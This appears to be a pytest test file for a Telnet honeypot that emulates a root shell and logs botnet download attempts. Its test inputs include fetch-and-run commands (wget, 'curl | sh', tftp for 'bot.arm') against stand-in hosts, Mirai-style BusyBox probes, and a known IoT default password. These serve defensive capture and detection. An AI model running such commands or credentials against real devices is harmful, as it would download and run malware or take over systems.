"""Working directory, filesystem, BusyBox, and download emulation in the Telnet shell."""

import socket
from unittest.mock import MagicMock, patch

import pytest

from honeypots.telnet_honeypot.app import CustomTelnetProtocol, TelnetHoneypot
from honeypots.telnet_honeypot.shell import MAX_SESSION_FILES, ShellSession


@pytest.fixture
def downloads():
    return []


@pytest.fixture
def shell(downloads):
    return ShellSession("ubuntu-srv01", "root", on_download=downloads.append)


def test_cd_changes_the_directory_that_later_commands_see(shell):
    assert shell.run("pwd") == "/root\n"
    assert shell.run("cd /tmp") == ""
    assert shell.run("pwd") == "/tmp\n"
    assert shell.prompt() == "root@ubuntu-srv01:/tmp# "
    assert shell.run("cd ..; pwd") == "/\n"
    assert shell.run("cd") == ""
    assert shell.prompt() == "root@ubuntu-srv01:~# "
    assert shell.run("cd Documents && pwd") == "/root/Documents\n"
    assert shell.prompt() == "root@ubuntu-srv01:~/Documents# "


def test_cd_to_a_missing_directory_fails_and_stays_put(shell):
    assert shell.run("cd /nonexistent") == "bash: cd: /nonexistent: No such file or directory\n"
    assert shell.run("cd /etc/passwd") == "bash: cd: /etc/passwd: Not a directory\n"
    assert shell.run("pwd") == "/root\n"


def test_cd_tmp_and_ls_is_empty_until_a_file_is_placed_there(shell):
    assert shell.run("cd /tmp && ls") == ""
    assert shell.run("touch probe && ls") == "probe\n"
    assert "probe" in shell.run("ls -la")


def test_ls_lists_the_directory_that_was_asked_for(shell):
    root = shell.run("ls /")
    assert (
        root.split() == "bin boot dev etc home lib lib64 media mnt opt proc root run sbin srv sys tmp usr var".split()
    )
    assert "passwd" in shell.run("ls /etc")
    long_root = shell.run("ls -la /")
    assert long_root.startswith("total ")
    assert " tmp\n" in long_root and "Documents" not in long_root
    assert shell.run("ls /nope") == "ls: cannot access '/nope': No such file or directory\n"


def test_home_listing_hides_dotfiles_unless_asked(shell):
    assert shell.run("ls") == "Documents  Downloads\n"
    hidden = shell.run("ls -a")
    assert hidden.split()[:2] == [".", ".."]
    assert ".bashrc" in hidden and ".ssh" in hidden
    long_listing = shell.run("ls -la")
    assert "drwxr-xr-x" in long_listing and "-rw-------" in long_listing


def test_unprivileged_user_has_their_own_home_and_cannot_write_system_directories():
    session = ShellSession("ubuntu-srv01", "alice")

    assert session.run("pwd") == "/home/alice\n"
    assert session.prompt() == "alice@ubuntu-srv01:~$ "
    assert session.run("ls /home") == "alice\n"
    assert session.run("touch /etc/cron.d/job") == "touch: cannot touch '/etc/cron.d/job': Permission denied\n"
    assert session.run("cd /tmp && touch ok && ls") == "ok\n"


def test_command_lists_follow_shell_rules(shell):
    assert shell.run("cd /nope && echo yes") == "bash: cd: /nope: No such file or directory\n"
    assert shell.run("cd /nope || echo fallback") == "bash: cd: /nope: No such file or directory\nfallback\n"
    assert shell.run("cd /tmp || cd /var/run || cd /mnt; pwd") == "/tmp\n"
    assert shell.run("false; echo after") == "after\n"
    assert shell.run("echo one; echo two") == "one\ntwo\n"


def test_pipelines_filter_or_swallow_output(shell):
    assert shell.run("cat /etc/passwd | grep root") == "root:x:0:0:root:/root:/bin/bash\n"
    assert shell.run("cat /proc/mounts | wc -l") == "7\n"
    assert shell.run("echo hello | sh") == ""


def test_redirected_output_creates_a_file_and_prints_nothing(shell):
    assert shell.run("cd /tmp; echo payload > .s; ls -a") == ".  ..  .s\n"
    assert shell.run("echo x > /dev/null") == ""
    assert shell.run("ls /nope 2>/dev/null") == ""


def test_echo_decodes_escapes_only_when_asked(shell):
    assert shell.run("echo -e '\\x41\\x4b\\x34\\x37'") == "AK47\n"
    assert shell.run("echo -ne '\\x6f\\x6b'") == "ok"
    assert shell.run("echo '\\x41'") == "\\x41\n"
    assert shell.run("echo -n hi") == "hi"
    assert shell.run("echo") == "\n"


def test_busybox_runs_applets_and_reports_unknown_ones_like_busybox(shell):
    assert shell.run("busybox").startswith("BusyBox v1.30.1")
    assert shell.run("/bin/busybox cat /proc/mounts").startswith("sysfs /sys sysfs")
    assert shell.run("busybox echo ok") == "ok\n"
    assert shell.run("/bin/busybox MIRAI") == "MIRAI: applet not found\n"
    assert shell.run("/bin/busybox cat /proc/mounts; /bin/busybox ECCHI").endswith("ECCHI: applet not found\n")
    assert "command not found" not in shell.run("busybox; busybox wget; busybox tftp; busybox chmod 777 /tmp")


def test_first_commands_of_a_loader_do_not_fail(shell):
    for command in ("enable", "sh", "wget", "curl", "tftp", "chmod 777 .", "cd /tmp", "/bin/busybox ps"):
        assert "command not found" not in shell.run(command), command
    assert shell.run("system") == "bash: system: command not found\n"


def test_wget_records_the_address_and_prints_a_completed_transfer(shell, downloads):
    output = shell.run("cd /tmp; wget http://198.51.100.7/bins/mips.sh")

    assert downloads == [
        {"tool": "wget", "url": "http://198.51.100.7/bins/mips.sh", "host": "198.51.100.7", "saved_as": "/tmp/mips.sh"}
    ]
    assert "Connecting to 198.51.100.7:80... connected." in output
    assert "'mips.sh' saved [1842/1842]" in output
    assert shell.run("ls") == "mips.sh\n"
    assert shell.run("chmod +x mips.sh; ./mips.sh") == ""
    assert shell.run("sh mips.sh") == ""


def test_wget_options_select_the_local_name_and_quiet_mode(shell, downloads):
    assert shell.run("wget -q -O /tmp/x http://198.51.100.7:8080/a") == ""
    assert downloads[-1]["saved_as"] == "/tmp/x"
    assert shell.run("ls /tmp") == "x\n"
    assert "198.51.100.7:8080" in shell.run("wget http://198.51.100.7:8080/a")


def test_curl_variants(shell, downloads):
    assert shell.run("curl http://198.51.100.7/a") == ""
    assert downloads[-1] == {"tool": "curl", "url": "http://198.51.100.7/a", "host": "198.51.100.7", "saved_as": ""}
    table = shell.run("cd /tmp; curl -O http://198.51.100.7/b.bin")
    assert table.startswith("  % Total")
    assert downloads[-1]["saved_as"] == "/tmp/b.bin"
    assert shell.run("curl -s -o c.bin http://198.51.100.7/c") == ""
    assert shell.run("ls") == "b.bin  c.bin\n"
    assert shell.run("curl http://198.51.100.7/x.sh | sh") == ""


def test_tftp_and_ftpget_are_recorded(shell, downloads):
    assert shell.run("cd /tmp; tftp -g -r bot.arm 198.51.100.9") == ""
    assert downloads[-1] == {
        "tool": "tftp",
        "url": "tftp://198.51.100.9/bot.arm",
        "host": "198.51.100.9",
        "saved_as": "/tmp/bot.arm",
    }
    shell.run("busybox ftpget 198.51.100.9 local.bin remote.bin")
    assert downloads[-1]["tool"] == "ftpget"
    assert downloads[-1]["host"] == "198.51.100.9"


def test_a_host_name_is_recorded_but_never_looked_up(shell, downloads):
    with (
        patch.object(socket, "getaddrinfo", side_effect=AssertionError("name lookup attempted")),
        patch.object(socket, "create_connection", side_effect=AssertionError("connection attempted")),
        patch.object(socket.socket, "connect", side_effect=AssertionError("connection attempted")),
    ):
        named = shell.run("wget http://payload.example.net/x.sh")
        literal = shell.run("wget http://198.51.100.7/x.sh; curl -O http://198.51.100.7/y; tftp -g -r z 198.51.100.7")

    assert named == "wget: unable to resolve host address 'payload.example.net'\n"
    assert "saved" in literal
    assert [request["url"] for request in downloads] == [
        "http://payload.example.net/x.sh",
        "http://198.51.100.7/x.sh",
        "http://198.51.100.7/y",
        "tftp://198.51.100.7/z",
    ]
    assert shell.run("curl http://payload.example.net/") == "curl: (6) Could not resolve host: payload.example.net\n"


def test_download_tools_without_an_address_print_usage(shell, downloads):
    assert shell.run("wget").startswith("wget: missing URL")
    assert shell.run("curl").startswith("curl: try 'curl --help'")
    assert "Usage: tftp" in shell.run("tftp")
    assert downloads == []


def test_session_filesystem_is_bounded(shell):
    for index in range(MAX_SESSION_FILES + 40):
        shell.run(f"touch /tmp/f{index}")

    assert len(shell.run("ls /tmp").split()) == MAX_SESSION_FILES


def test_long_command_lines_are_bounded(shell):
    output = shell.run(";".join(["echo x"] * 500))

    assert 0 < output.count("x\n") <= 64


def _protocol(events):
    honeypot = TelnetHoneypot({"id": "telnet-shell", "type": "telnet", "port": 1}, event_callback=events.append)
    protocol = CustomTelnetProtocol(honeypot)
    protocol.transport = MagicMock()
    protocol.transport.getPeer.return_value = MagicMock(host="203.0.113.9", port=40000)
    protocol.connectionMade()
    protocol.dataReceived(b"root\r\n")
    protocol.dataReceived(b"xc3511\r\n")
    return protocol


def _written(protocol):
    return b"".join(call.args[0] for call in protocol.transport.write.call_args_list).decode()


def test_session_over_the_protocol_captures_the_payload_address():
    events = []
    protocol = _protocol(events)
    protocol.transport.write.reset_mock()

    protocol.dataReceived(b"cd /tmp && ls\r\n")
    protocol.dataReceived(b"wget http://198.51.100.7/bins.sh\r\n")
    protocol.dataReceived(b"/bin/busybox MIRAI\r\n")

    written = _written(protocol)
    assert "command not found" not in written
    assert "root@ubuntu-srv01:/tmp# " in written
    assert "MIRAI: applet not found" in written
    download = [event for event in events if event["event_type"] == "telnet_download_attempt"]
    assert len(download) == 1
    assert download[0]["severity"] == "high"
    assert download[0]["data"]["url"] == "http://198.51.100.7/bins.sh"
    assert download[0]["data"]["saved_as"] == "/tmp/bins.sh"
    assert download[0]["source_ip"] == "203.0.113.9"
    assert download[0]["session_id"]
    suspicious = [
        event["data"]["command_text"] for event in events if event["event_type"] == "telnet_suspicious_command"
    ]
    assert suspicious == ["wget http://198.51.100.7/bins.sh", "/bin/busybox MIRAI"]


@pytest.mark.parametrize(
    "command,expected",
    [
        ("/bin/busybox MIRAI", True),
        ("busybox ECCHI", True),
        ("busybox OWARI_1", True),
        ("busybox ls", False),
        ("busybox", False),
        ("ls -la", False),
    ],
)
def test_applet_probes_are_classified_as_suspicious(command, expected):
    honeypot = TelnetHoneypot({"id": "telnet-probe", "type": "telnet", "port": 1})

    assert honeypot.is_suspicious_command(command) is expected
